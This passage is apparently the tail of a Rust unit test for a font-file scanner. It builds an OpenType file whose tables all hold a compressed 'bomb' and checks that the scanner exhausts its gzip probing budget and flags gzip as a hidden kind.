    let tables: Vec<(&[u8; 4], &[u8])> = tags.iter().map(|t| (t, bomb.as_slice())).collect();
    let bytes = build_sfnt(*b"OTTO", &tables);
    let mut report = Report {
        structure_ok: true,
        scan_budget: u64::MAX,
        gzip_budget: gzip_probe_budget(bytes.len()),
        ..Report::default()
    };
    let (entries, dir_end) = read_sfnt_dir(&bytes, 0, &mut report);
    record_tables(&bytes, dir_end, &entries, &mut report);
    assert_eq!(report.gzip_budget, 0);
    // Probed alone, every table spends the 64 KiB output cap.
    assert!(512 * (64 << 10) > 8 * gzip_probe_budget(bytes.len()));
    assert!(report.hidden_kinds.contains(&"gzip"));
}
